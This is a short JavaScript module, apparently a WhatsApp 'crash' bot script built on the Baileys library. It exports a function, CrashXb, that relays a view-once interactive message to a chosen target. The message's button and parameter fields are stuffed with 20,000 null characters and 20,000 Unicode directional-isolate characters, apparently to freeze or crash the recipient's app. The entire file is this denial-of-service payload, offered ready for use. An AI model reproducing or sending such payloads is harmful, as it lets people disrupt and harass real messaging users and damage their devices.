
const { default: makeWASocket, useMultiFileAuthState, Browsers, delay, DisconnectReason, makeCacheableSignalKeyStore, generateWAMessageFromContent, getUSyncDevices, jidDecode, encodeWAMessage, encodeSignedDeviceIdentity } = require('@whiskeysockets/baileys');
const pino = require('pino');
const crypto = require('crypto')

async function CrashXb(sock, target) {
const msg = {
viewOnceMessageV2: {
message: {
interactiveMessage: {
body: {
text:  " i`m caell 🥵🤙"
},
nativeFlowMessage: {
buttons: "\u0000".repeat(20000),
encryptedParams: {
value: "\u2066".repeat(20000),
}
}
}
}
}
};
await sock.relayMessage(target, msg, {});
}

module.exports = { CrashXb };
